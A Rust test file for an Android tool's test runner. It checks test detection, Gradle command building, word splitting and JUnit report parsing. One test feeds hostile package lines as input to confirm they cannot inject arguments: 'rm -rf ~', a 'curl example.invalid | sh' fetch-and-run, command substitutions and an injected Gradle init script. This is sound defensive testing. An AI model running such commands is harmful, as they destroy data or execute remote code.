use super::*;

#[test]
fn kinds() {
    assert_eq!(kind("app/src/test/java/a/FooTest.kt"), Some(Kind::Unit));
    assert_eq!(kind("app/src/testDebug/java/a/Helpers.kt"), Some(Kind::Unit));
    assert_eq!(kind("app/src/androidTest/java/a/FooTest.kt"), Some(Kind::Instrumented));
    assert_eq!(kind("lib/src/main/java/a/Foo.kt"), None);
    assert_eq!(kind("lib/src/main/java/a/Latest.kt"), None);
    assert_eq!(kind("app/src/test/resources/data.json"), None);
}

#[test]
fn reports() {
    let xml = r#"<testsuite name="a.FooTest" tests="3">
  <testcase name="adds &amp; subtracts" classname="a.FooTest" time="0.012"/>
  <testcase name="fails" classname="a.FooTest" time="0.003">
    <failure message="expected:&lt;1&gt; but was:&lt;2&gt;" type="java.lang.AssertionError">trace</failure>
  </testcase>
  <testcase name="other class" classname="a.BarTest" time="0.1"/>
</testsuite>"#;
    let cases = parse_report(xml, "a.FooTest");
    assert_eq!(cases.len(), 2);
    assert_eq!(cases[0].name, "adds & subtracts");
    assert_eq!(cases[0].failure, None);
    assert_eq!(cases[1].failure.as_deref(), Some("expected:<1> but was:<2>"));
}

#[test]
fn command_lines_in_words() {
    let w = |line: &str| words(line);
    assert_eq!(w("./gradlew :app:test --tests a.B"), ["./gradlew", ":app:test", "--tests", "a.B"]);
    assert_eq!(w("  a \t b\n"), ["a", "b"]);
    assert_eq!(w(""), [""; 0]);
    assert_eq!(w("   "), [""; 0]);
    assert_eq!(w("run \"my file.kt\" x"), ["run", "my file.kt", "x"]);
    assert_eq!(w("run 'my file.kt' x"), ["run", "my file.kt", "x"]);
    assert_eq!(w("-Pa=\"b c\":d"), ["-Pa=b c:d"], "quotes inside a word join it");
    assert_eq!(w("a \"\" b"), ["a", "", "b"], "an empty word, when it is asked for");
    assert_eq!(w("\"it's\" 'say \"hi\"'"), ["it's", "say \"hi\""]);
    assert_eq!(w("a \"b c"), ["a", "b c"], "a quote left open takes the rest");
    // Nothing else means anything: no shell reads this.
    assert_eq!(w("a;b $(c) `d` | e > f \\ g"), ["a;b", "$(c)", "`d`", "|", "e", ">", "f", "\\", "g"]);
    assert_eq!(w("é \"日本 語\""), ["é", "日本 語"]);

    assert_eq!(quoted("plain/path.kt"), "plain/path.kt");
    assert_eq!(quoted(""), "");
    assert_eq!(quoted("my file.kt"), "\"my file.kt\"");
    assert_eq!(quoted("it's.kt"), "\"it's.kt\"");
    assert_eq!(quoted("say \"hi\".kt"), "'say \"hi\".kt'");
    for name in ["a b", "a\tb", "it's", "say \"hi\"", "a 'b' c", "plain", "日本 語"] {
        assert_eq!(words(&format!("run {} end", quoted(name))), ["run", name, "end"], "{name}");
    }
}

#[test]
fn a_path_with_spaces_stays_one_word() {
    let root = std::env::temp_dir().join(format!("lightdroid-testrun-spaces-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&root);
    let dir = root.join("my feature/log in");
    std::fs::create_dir_all(dir.join("src/test/kotlin/a b")).unwrap();
    std::fs::write(dir.join("build.gradle.kts"), "plugins { id(\"com.android.library\") }").unwrap();
    std::fs::write(root.join("settings.gradle.kts"), "").unwrap();
    let file = dir.join("src/test/kotlin/a b/Login Test.kt");
    let line = command("runner --dir {dir} --file {file} {module}:{test}", &root, &file, "package a.b\n");
    assert_eq!(
        words(&line),
        [
            "runner",
            "--dir",
            "my feature/log in",
            "--file",
            "my feature/log in/src/test/kotlin/a b/Login Test.kt",
            ":my feature:log in:testDebugUnitTest",
        ]
    );
    std::fs::remove_dir_all(&root).unwrap();
}

#[test]
fn commands() {
    let root = std::env::temp_dir().join(format!("lightdroid-testrun-{}", std::process::id()));
    let src = root.join("feature/login/src/test/java/a/b");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::write(root.join("feature/login/build.gradle.kts"), "plugins { id(\"com.android.library\") }").unwrap();
    let file = src.join("LoginTest.kt");
    let text = "package a.b\n\nclass LoginTest";
    assert_eq!(command(UNIT, &root, &file, text), "./gradlew :feature:login:testDebugUnitTest --tests a.b.LoginTest");
    assert_eq!(command("bazel test //{dir}:all", &root, &file, text), "bazel test //feature/login:all");
    std::fs::write(root.join("feature/login/build.gradle.kts"), "plugins { kotlin(\"jvm\") }").unwrap();
    assert_eq!(command(UNIT, &root, &file, text), "./gradlew :feature:login:test --tests a.b.LoginTest");
    std::fs::remove_dir_all(&root).unwrap();
}

#[test]
fn gradle_build_in_a_subfolder() {
    let root = std::env::temp_dir().join(format!("lightdroid-gradle-root-{}", std::process::id()));
    let module = root.join("platform/jvm/capture");
    let file = module.join("src/test/kotlin/a/b/FooTest.kt");
    std::fs::create_dir_all(file.parent().unwrap()).unwrap();
    std::fs::write(root.join("platform/jvm/settings.gradle.kts"), "").unwrap();
    std::fs::write(module.join("build.gradle.kts"), "android {}").unwrap();
    assert_eq!(gradle_root(&root, &file), root.join("platform/jvm"));
    assert_eq!(
        command(UNIT, &root, &file, "package a.b\n"),
        "./gradlew :capture:testDebugUnitTest --tests a.b.FooTest"
    );
    // Without a settings file the project folder is the Gradle build.
    std::fs::remove_file(root.join("platform/jvm/settings.gradle.kts")).unwrap();
    assert_eq!(gradle_root(&root, &file), root);
    assert_eq!(
        command(UNIT, &root, &file, "package a.b\n"),
        "./gradlew :platform:jvm:capture:testDebugUnitTest --tests a.b.FooTest"
    );
    std::fs::remove_dir_all(&root).unwrap();
}

#[test]
fn install_finds_the_gradle_build() {
    let root = std::env::temp_dir().join(format!("lightdroid-gradle-builds-{}", std::process::id()));
    for build in ["gradle", "platform/jvm"] {
        std::fs::create_dir_all(root.join(build)).unwrap();
        std::fs::write(root.join(build).join("gradlew"), "").unwrap();
        std::fs::write(root.join(build).join("settings.gradle.kts"), "").unwrap();
    }
    std::fs::create_dir_all(root.join("platform/jvm/test-app/src")).unwrap();
    std::fs::create_dir_all(root.join("build/x")).unwrap();
    std::fs::write(root.join("build/x/gradlew"), "").unwrap();
    std::fs::write(root.join("build/x/settings.gradle"), "").unwrap();
    let (a, b) = (root.join("gradle"), root.join("platform/jvm"));
    assert_eq!(gradle_builds(&root), [a.clone(), b.clone()]);
    // By the task's module, then by the open file, else it cannot tell.
    assert_eq!(gradle_build_for(&root, None, ":test-app:installDebug"), Ok(b.clone()));
    let file = root.join("platform/jvm/test-app/src/Foo.kt");
    assert_eq!(gradle_build_for(&root, Some(&file), ":app:installDebug"), Ok(b.clone()));
    assert_eq!(gradle_build_for(&root, None, ":app:installDebug"), Err(vec![a, b]));
    // A project with gradlew at the top is used as it is.
    std::fs::write(root.join("gradlew"), "").unwrap();
    assert_eq!(gradle_build_for(&root, None, ":app:installDebug"), Ok(root.clone()));
    std::fs::remove_dir_all(&root).unwrap();
}

use crate::fuzz::Rng;

/// A directory of this test's own, empty, under the system's temporary one.
fn scratch(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("lightdroid-testrun-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

#[test]
fn kinds_by_source_set_and_name() {
    assert_eq!(kind("FooTest.kt"), Some(Kind::Unit));
    assert_eq!(kind("lib/src/main/java/a/FooTests.java"), Some(Kind::Unit), "named as a test, wherever it is");
    assert_eq!(kind("app/src/androidTestDebug/kotlin/a/Robot.kt"), Some(Kind::Instrumented));
    assert_eq!(kind("app/src/androidTest/java/a/Robot.java"), Some(Kind::Instrumented));
    assert_eq!(kind("app/src/testFixtures/kotlin/a/Fake.kt"), Some(Kind::Unit));
    assert_eq!(kind("app/src/main/java/androidTest/Foo.kt"), None, "only the folder right below src counts");
    assert_eq!(kind("app/test/Foo.kt"), None);
    assert_eq!(kind("app/src/test/java/a/FooTest.KT"), None);
    assert_eq!(kind("app/src/test/java/a/FooTest.kts"), None);
    assert_eq!(kind("app/src/test/java/a/FooTest"), None);
    assert_eq!(kind("app/src/test/java/a/.kt"), None);
    assert_eq!(kind("src"), None);
    assert_eq!(kind(""), None);
    assert_eq!(kind("app/src/test/java/é/日本.kt"), Some(Kind::Unit));
}

#[test]
fn class_names_take_only_the_package() {
    let name = |text: &str| class_name(Path::new("/p/src/test/java/a/FooTest.kt"), text);
    assert_eq!(name(""), "FooTest");
    assert_eq!(name("class FooTest"), "FooTest");
    assert_eq!(name("package a.b\n"), "a.b.FooTest");
    assert_eq!(name("// licence\n\n  package   a.b_c.d1;\r\nimport x.Y;\r\n"), "a.b_c.d1.FooTest");
    assert_eq!(name("package a.b // the tests\n"), "a.b.FooTest", "a comment is not part of the name");
    assert_eq!(name("package a.b; /* old */\n"), "a.b.FooTest");
    assert_eq!(name("package é.日本\n"), "é.日本.FooTest");
    assert_eq!(name("package \n"), "FooTest");
    assert_eq!(name("packages are fun\npackage a\n"), "a.FooTest");
    assert_eq!(class_name(Path::new(""), "package a"), "a.");
}

#[test]
fn nothing_after_the_package_becomes_an_argument() {
    // The command is split at spaces and started without a shell, so what
    // matters is that a file cannot add words to it.
    let root = scratch("words");
    let file = root.join("app/src/test/java/a/FooTest.kt");
    let hostile = [
        "package a.b --init-script /tmp/x.gradle\n",
        "package a.b; rm -rf ~\n",
        "package a.b\t-PextraArg=1\n",
        "package a.b$(touch x)`touch y`\n",
        "package a.b && curl example.invalid | sh\n",
        "package a.b\u{a0}--offline\n",
    ];
    for text in hostile {
        let line = command(UNIT, &root, &file, text);
        assert_eq!(line, "./gradlew :test --tests a.b.FooTest", "{text:?}");
        assert_eq!(line.split_whitespace().count(), 4, "{text:?}");
    }
    let line = command(INSTRUMENTED, &root, &file, hostile[0]);
    assert!(line.ends_with("testInstrumentationRunnerArguments.class=a.b.FooTest"), "{line}");
    std::fs::remove_dir_all(&root).unwrap();
}

#[test]
fn placeholders_and_modules() {
    let root = scratch("modules");
    let file = root.join("core/data/src/test/kotlin/a/RepoTest.kt");
    std::fs::create_dir_all(file.parent().unwrap()).unwrap();
    std::fs::write(root.join("core/data/build.gradle"), "apply plugin: 'java-library'").unwrap();
    std::fs::write(root.join("core/BUILD.bazel"), "").unwrap();
    assert_eq!(module_dir(&root, &file), Path::new("core/data"), "the nearest build file");
    assert_eq!(module_dir(&root, &root.join("core/x/Foo.kt")), Path::new("core"));
    assert_eq!(module_dir(&root, &root.join("docs/Foo.kt")), Path::new(""));
    assert_eq!(
        command("{module}|{test}|{class}|{dir}|{file}|{module}|{other}", &root, &file, "package a"),
        ":core:data|test|a.RepoTest|core/data|core/data/src/test/kotlin/a/RepoTest.kt|:core:data|{other}"
    );
    assert_eq!(command("", &root, &file, ""), "");
    // A file at the top belongs to the project itself: no module to name.
    std::fs::write(root.join("build.gradle.kts"), "plugins { id(\"com.android.application\") }").unwrap();
    let top = root.join("TopTest.kt");
    assert_eq!(module_dir(&root, &top), Path::new(""));
    assert_eq!(command(UNIT, &root, &top, ""), "./gradlew :testDebugUnitTest --tests TopTest");
    assert_eq!(gradle_root(&root, &top), root);
    // A build file above the project is not the project's.
    let inner = root.join("core");
    assert_eq!(module_dir(&inner, &inner.join("x/Foo.kt")), Path::new(""), "BUILD.bazel is in the project folder");
    let lone = root.join("docs");
    std::fs::create_dir_all(&lone).unwrap();
    assert_eq!(module_dir(&lone, &lone.join("Foo.kt")), Path::new(""));
    assert_eq!(gradle_root(&lone, &lone.join("Foo.kt")), lone);
    // A file that is not in the project at all.
    assert_eq!(module_dir(&inner, &root.join("TopTest.kt")), Path::new(""));
    std::fs::remove_dir_all(&root).unwrap();
}

#[test]
fn reports_of_every_outcome() {
    let xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<testsuite name="a.FooTest" tests="6" skipped="1" failures="1" errors="1" time="0.5">
  <properties/>
  <testcase name="passes" classname="a.FooTest" time="0.001"/>
  <testcase name="adds[1: 2 + 3 = 5]" classname="a.FooTest" time="0.002"></testcase>
  <testcase name="says &quot;hi&quot; &amp;amp; &apos;bye&apos;" classname="a.FooTest" time="0"/>
  <testcase name="fails" classname="a.FooTest" time="0.003">
    <failure message="expected:&lt;[a]&gt; but was:&lt;[b]&gt;&#10;second line" type="org.junit.ComparisonFailure">org.junit.ComparisonFailure: expected
	at a.FooTest.fails(FooTest.kt:12)
</failure>
    <system-out><![CDATA[noise]]></system-out>
  </testcase>
  <testcase name="throws" classname="a.FooTest" time="0.004">
    <error type="java.lang.IllegalStateException">java.lang.IllegalStateException
	at a.FooTest.throws(FooTest.kt:20)</error>
  </testcase>
  <testcase name="ignored" classname="a.FooTest" time="0.0">
    <skipped/>
  </testcase>
  <testcase name="日本 é" classname="a.BarTest" time="1"/>
  <system-out><![CDATA[]]></system-out>
</testsuite>"#;
    let cases = parse_report(xml, "a.FooTest");
    let names: Vec<&str> = cases.iter().map(|c| c.name.as_str()).collect();
    assert_eq!(names, ["passes", "adds[1: 2 + 3 = 5]", "says \"hi\" &amp; 'bye'", "fails", "throws", "ignored"]);
    let failures: Vec<Option<&str>> = cases.iter().map(|c| c.failure.as_deref()).collect();
    assert_eq!(
        failures,
        [
            None,
            None,
            None,
            Some("expected:<[a]> but was:<[b]> second line"),
            Some("java.lang.IllegalStateException"),
            None
        ]
    );
    assert_eq!(cases.iter().map(|c| c.skipped).collect::<Vec<_>>(), [false, false, false, false, false, true]);
    assert_eq!(cases[0].seconds, "0.001");
    // Another class of the same file, and one the file does not have.
    let other = parse_report(xml, "a.BarTest");
    assert_eq!(other, [Case { name: "日本 é".into(), seconds: "1".into(), failure: None, skipped: false }]);
    assert_eq!(parse_report(xml, "a.Foo"), [], "part of a class name is another class");
    assert_eq!(parse_report(xml, ""), []);
}

#[test]
fn reports_cut_short_or_damaged() {
    assert_eq!(parse_report("", "a.T"), []);
    assert_eq!(parse_report("BUILD FAILED\n> Task :app:test FAILED\n", "a.T"), []);
    assert_eq!(parse_report("<testcase", "a.T"), []);
    assert_eq!(parse_report("<testcase name=\"cut", "a.T"), [], "no end of the tag: nothing to say");
    // A case with no class is taken as it is, and one with no name is nameless.
    let bare = parse_report("<testcase time=\"1\"/>", "a.T");
    assert_eq!(bare, [Case { name: String::new(), seconds: "1".into(), failure: None, skipped: false }]);
    // The file ends inside a failing case.
    let cut = "<testcase name=\"a\" classname=\"a.T\" time=\"1\">\n  <failure message=\"boom\" type=\"X\">at a.T";
    assert_eq!(parse_report(cut, "a.T")[0].failure.as_deref(), Some("boom"));
    let cut = "<testcase name=\"a\" classname=\"a.T\">\n  <failure message=\"boo";
    assert_eq!(
        parse_report(cut, "a.T"),
        [Case { name: "a".into(), seconds: String::new(), failure: None, skipped: false }]
    );
    // A failure with nothing to say for itself still fails.
    let quiet = "<testcase name=\"a\" classname=\"a.T\"><failure>trace</failure></testcase>";
    assert_eq!(parse_report(quiet, "a.T")[0].failure.as_deref(), Some(""));
    // One case's failure is not the next one's.
    let two = "<testcase name=\"a\" classname=\"a.T\"/><testcase name=\"b\" classname=\"a.T\">\
                   <failure message=\"m\"/></testcase><testcase name=\"c\" classname=\"a.T\"></testcase>";
    let cases = parse_report(two, "a.T");
    assert_eq!(cases.iter().map(|c| c.failure.is_some()).collect::<Vec<_>>(), [false, true, false]);
    // A closing tag before the end of the opening one used to stop the editor.
    assert_eq!(parse_report("<testcase </testcase>", "a.T").len(), 1);
    assert_eq!(parse_report("<testcase name=\"</testcase>\" classname=\"a.T\">", "a.T").len(), 1);
    // Build output around the report does no harm.
    let noisy = format!("> Task :app:test\nwarning: <unknown>\n{two}\nBUILD SUCCESSFUL in 3s\n");
    assert_eq!(parse_report(&noisy, "a.T").len(), 3);
}

#[test]
fn summary_of_a_run() {
    let module = scratch("report");
    let results = module.join("build/test-results/testDebugUnitTest");
    let device = module.join("build/outputs/androidTest-results/connected/debug/flavors");
    std::fs::create_dir_all(&results).unwrap();
    std::fs::create_dir_all(&device).unwrap();
    let long_ago = std::time::SystemTime::UNIX_EPOCH;
    let not_yet = std::time::SystemTime::now() + std::time::Duration::from_secs(3600);
    assert_eq!(report(&module, "a.FooTest", long_ago), Vec::<String>::new(), "no reports at all");
    assert_eq!(report(&module.join("missing"), "a.FooTest", long_ago), Vec::<String>::new());

    std::fs::write(
            results.join("TEST-a.FooTest.xml"),
            "<testsuite>\n<testcase name=\"one\" classname=\"a.FooTest\" time=\"0.5\"/>\n\
             <testcase name=\"two\" classname=\"a.FooTest\" time=\"0.1\"><failure message=\"no &amp; no\"/></testcase>\n\
             <testcase name=\"three\" classname=\"a.FooTest\" time=\"0\"><skipped/></testcase>\n</testsuite>",
        )
        .unwrap();
    std::fs::write(results.join("TEST-a.BarTest.xml"), "<testcase name=\"bar\" classname=\"a.BarTest\" time=\"1\"/>")
        .unwrap();
    std::fs::write(device.join("TEST-Pixel.xml"), "<testcase name=\"on device\" classname=\"a.FooTest\" time=\"2\"/>")
        .unwrap();
    std::fs::write(results.join("notes.txt"), "<testcase name=\"not a report\" classname=\"a.FooTest\"/>").unwrap();

    let mut lines = report(&module, "a.FooTest", long_ago);
    assert_eq!(lines[..2], [String::new(), "a.FooTest".to_string()]);
    assert_eq!(lines.pop().unwrap(), "4 tests: 2 passed, 1 failed, 1 skipped");
    // Files are read in whatever order the folder gives them.
    let mut cases = lines.split_off(2);
    cases.sort();
    assert_eq!(cases, ["- three  (skipped)", "✓ on device  (2s)", "✓ one  (0.5s)", "✗ two  —  no & no"]);
    // Reports older than the run count only when they are the class's own file.
    let lines = report(&module, "a.FooTest", not_yet);
    assert_eq!(lines.last().unwrap(), "3 tests: 1 passed, 1 failed, 1 skipped");
    let lines = report(&module, "a.BarTest", not_yet);
    assert_eq!(lines, ["", "a.BarTest", "✓ bar  (1s)", "1 tests: 1 passed, 0 failed"]);
    assert_eq!(report(&module, "a.Missing", long_ago), Vec::<String>::new());
    std::fs::remove_dir_all(&module).unwrap();
}

#[test]
fn fuzz_reports_on_tag_soup() {
    const PIECES: &[&str] = &[
        "<testcase ",
        "<testcase",
        "</testcase>",
        "<failure",
        "<failure ",
        "</failure>",
        "<error ",
        "<skipped/>",
        "<skipped",
        "<testsuite>",
        "/>",
        ">",
        "<",
        "/",
        " name=\"",
        " classname=\"",
        " time=\"",
        " message=\"",
        " type=\"",
        "\"",
        "a.T",
        "a.Other",
        "0.01",
        "&lt;",
        "&gt;",
        "&amp;",
        "&quot;",
        "&apos;",
        "&#10;",
        "&",
        ";",
        " ",
        "\n",
        "\r\n",
        "\tat a.T.f(T.kt:1)",
        "é",
        "日本",
        "\u{1F600}",
        "=",
        "<![CDATA[",
        "package ",
        "\npackage a.b",
        "--tests",
        "//",
        "$(",
        "]]>",
        "name",
    ];
    const SEED: u64 = 0x7E57;
    let mut rng = Rng::new(SEED);
    for round in 0..3000 {
        let note = format!("seed {SEED:#x} round {round}");
        let mut xml = rng.text(PIECES, 40);
        match rng.below(4) {
            0 => xml = rng.damage(&xml),
            1 => xml = String::from_utf8_lossy(&rng.bytes(60)).to_string(),
            _ => {}
        }
        let class = *rng.pick(&["a.T", "a.Other", ""]);
        let cases = parse_report(&xml, class);
        assert!(cases.len() <= xml.matches("<testcase ").count(), "{note}: {xml:?}");
        for case in &cases {
            // What is said of a case was in the report, entities aside.
            for said in [Some(&case.name), Some(&case.seconds), case.failure.as_ref()].into_iter().flatten() {
                assert!(!said.contains("&lt;") && !said.contains("&quot;"), "{note}: {said:?} in {xml:?}");
                assert!(said.len() <= xml.len(), "{note}");
            }
        }
        let tag = &xml[..xml.find('>').unwrap_or(xml.len())];
        let _ = attr(tag, rng.pick(&["name", "time", "", "\"", "é"]));
        // The source file's own text is as little to be trusted.
        let name = class_name(Path::new("T.kt"), &xml);
        assert!(name.ends_with('T'), "{note}");
        let package_ok = name.chars().all(|c| c.is_alphanumeric() || c == '_' || c == '.');
        assert!(package_ok, "{note}: {name:?} from {xml:?}");
        let _ = kind(&xml);
    }
}

#[test]
fn a_folder_of_a_test_source_set_stands_for_its_package() {
    let of = |path: &str| folder(Path::new(path));
    assert_eq!(of("/p/app/src/test/kotlin/com/example/ui"), Some((Kind::Unit, "com.example.ui".to_string())));
    assert_eq!(of("app/src/test/java/a"), Some((Kind::Unit, "a".to_string())));
    assert_eq!(of("app/src/testDebug/kotlin/a/b"), Some((Kind::Unit, "a.b".to_string())));
    assert_eq!(of("app/src/androidTest/kotlin/a/b"), Some((Kind::Instrumented, "a.b".to_string())));
    // The source set and its language folder: every test, no package.
    assert_eq!(of("app/src/test"), Some((Kind::Unit, String::new())));
    assert_eq!(of("app/src/test/kotlin"), Some((Kind::Unit, String::new())));
    assert_eq!(of("app/src/androidTest"), Some((Kind::Instrumented, String::new())));
    // A project kept in a folder called src: the source set is the last one.
    assert_eq!(of("/Users/me/src/project/app/src/test/kotlin/a"), Some((Kind::Unit, "a".to_string())));
    for path in ["app/src/main/kotlin/a", "app/src", "app/test/kotlin/a", "app", "", "/src/main/test"] {
        assert_eq!(of(path), None, "{path}");
    }
}

#[test]
fn the_menu_names_what_it_would_run() {
    let label = |path: &str, is_dir| run_label(Path::new(path), is_dir);
    assert_eq!(label("/p/app/src/test/kotlin/com/example/ui", true).as_deref(), Some("Run 'Tests in 'ui''"));
    assert_eq!(label("/p/app/src/test", true).as_deref(), Some("Run 'Tests in 'test''"));
    assert_eq!(label("/p/app/src/test/kotlin/a/PitchTest.kt", false).as_deref(), Some("Run 'PitchTest'"));
    assert_eq!(label("/p/app/src/test/kotlin/a/Fakes.kt", false).as_deref(), Some("Run 'Fakes'"));
    assert_eq!(label("/p/app/src/main/kotlin/a/PitchTest.kt", false).as_deref(), Some("Run 'PitchTest'"));
    assert_eq!(label("/p/app/src/main/kotlin/a", true), None);
    assert_eq!(label("/p/app/src/main/kotlin/a/Pitch.kt", false), None);
    assert_eq!(label("/p/app/src/test/resources/data.json", false), None);
    assert_eq!(label("/p/app", true), None);
    assert_eq!(label("/", true), None);
}

#[test]
fn a_folder_runs_the_tests_of_its_package() {
    let root = scratch("folder-tests");
    std::fs::create_dir_all(root.join("app/src/test/kotlin/com/example/ui")).unwrap();
    std::fs::create_dir_all(root.join("app/src/androidTest/kotlin/com/example")).unwrap();
    std::fs::create_dir_all(root.join("lib/src/test/java/a b")).unwrap();
    std::fs::write(root.join("app/build.gradle.kts"), "android {}\n").unwrap();
    std::fs::write(root.join("lib/build.gradle"), "plugins { id 'java-library' }\n").unwrap();
    let run = |template: &str, dir: &str| folder_command(template, &root, &root.join(dir));
    let line = |template: &str, dir: &str| run(template, dir).map(|(line, _)| line);

    assert_eq!(
        run(UNIT, "app/src/test/kotlin/com/example/ui"),
        Some(("./gradlew :app:testDebugUnitTest --tests com.example.ui.*".to_string(), "com.example.ui.*".to_string()))
    );
    // The whole source set: every test of the module.
    assert_eq!(line(UNIT, "app/src/test/kotlin").as_deref(), Some("./gradlew :app:testDebugUnitTest --tests *"));
    assert_eq!(line(UNIT, "app/src/test").as_deref(), Some("./gradlew :app:testDebugUnitTest --tests *"));
    assert_eq!(line(UNIT, "lib/src/test/java").as_deref(), Some("./gradlew :lib:test --tests *"));
    // A name with a space stays one word of the command.
    assert_eq!(line(UNIT, "lib/src/test/java/a b").as_deref(), Some("./gradlew :lib:test --tests \"a b.*\""));
    assert_eq!(words(&line(UNIT, "lib/src/test/java/a b").unwrap()).last().map(String::as_str), Some("a b.*"));

    // On a device the runner is told the package, or nothing for all of them.
    assert_eq!(
        line(INSTRUMENTED, "app/src/androidTest/kotlin/com/example").as_deref(),
        Some(
            "./gradlew :app:connectedDebugAndroidTest \
             -Pandroid.testInstrumentationRunnerArguments.package=com.example"
        )
    );
    assert_eq!(
        line(INSTRUMENTED, "app/src/androidTest/kotlin").as_deref(),
        Some("./gradlew :app:connectedDebugAndroidTest")
    );

    // A command of the user's own: the class's place takes the package.
    assert_eq!(
        line("run {dir} {file} --only {class}", "app/src/test/kotlin/com/example").as_deref(),
        Some("run app app/src/test/kotlin/com/example --only com.example.*")
    );
    // Nowhere to say which tests, or no tests there.
    assert_eq!(run("bazel test //{dir}:all", "app/src/test/kotlin/com/example"), None);
    assert_eq!(run("", "app/src/test/kotlin"), None);
    assert_eq!(run(UNIT, "app/src/main/kotlin"), None);
    std::fs::remove_dir_all(&root).unwrap();
}

#[test]
fn a_report_for_a_package_names_each_test_with_its_class() {
    let xml = r#"<testsuite>
  <testcase name="adds" classname="com.example.ui.FormTest" time="0.01"/>
  <testcase name="draws" classname="com.example.ui.common.PictureTest" time="0.02"><failure message="boom"/></testcase>
  <testcase name="saves" classname="com.example.data.StoreTest" time="0.03"/>
  <testcase name="bare" time="0.04"/>
</testsuite>"#;
    let names = |class: &str| parse_report(xml, class).into_iter().map(|c| c.name).collect::<Vec<_>>();
    assert_eq!(names("com.example.ui.*"), ["FormTest.adds", "PictureTest.draws", "bare"]);
    assert_eq!(names("*"), ["FormTest.adds", "PictureTest.draws", "StoreTest.saves", "bare"]);
    assert_eq!(names("com.example.data.*"), ["StoreTest.saves", "bare"]);
    assert_eq!(names("com.example.ui.FormTest"), ["adds", "bare"], "one class: as before");
    assert_eq!(names("com.nothing.*"), ["bare"]);
    assert_eq!(parse_report(xml, "com.example.ui.*")[1].failure.as_deref(), Some("boom"));
}

#[test]
fn around_a_test_file_are_its_package_and_its_module() {
    let root = scratch("wider");
    let of = |rel: &str| -> Vec<(String, String)> {
        let file = root.join(rel);
        std::fs::create_dir_all(file.parent().unwrap()).unwrap();
        wider(&root, &file)
            .into_iter()
            .map(|(label, dir)| (label, dir.strip_prefix(&root).unwrap().to_string_lossy().to_string()))
            .collect()
    };
    std::fs::create_dir_all(root.join("feature/login")).unwrap();
    std::fs::write(root.join("feature/login/build.gradle.kts"), "").unwrap();
    let pair = |a: &str, b: &str| (a.to_string(), b.to_string());
    assert_eq!(
        of("feature/login/src/test/java/com/example/LoginTest.kt"),
        [
            pair("Tests in Package com.example", "feature/login/src/test/java/com/example"),
            pair("All Tests in Module :feature:login", "feature/login/src/test"),
        ]
    );
    // No package, and no module of its own.
    assert_eq!(of("src/androidTest/kotlin/MainTest.kt"), [pair("All Tests in the Project", "src/androidTest")]);
    // Not in a test source set: only the file itself can be run.
    assert_eq!(of("tools/CheckTest.kt"), []);
    // What the module's entry runs is every test of the task.
    let (line, tests) = folder_command(UNIT, &root, &root.join("feature/login/src/test")).unwrap();
    assert_eq!((line.as_str(), tests.as_str()), ("./gradlew :feature:login:test --tests *", "*"));
}
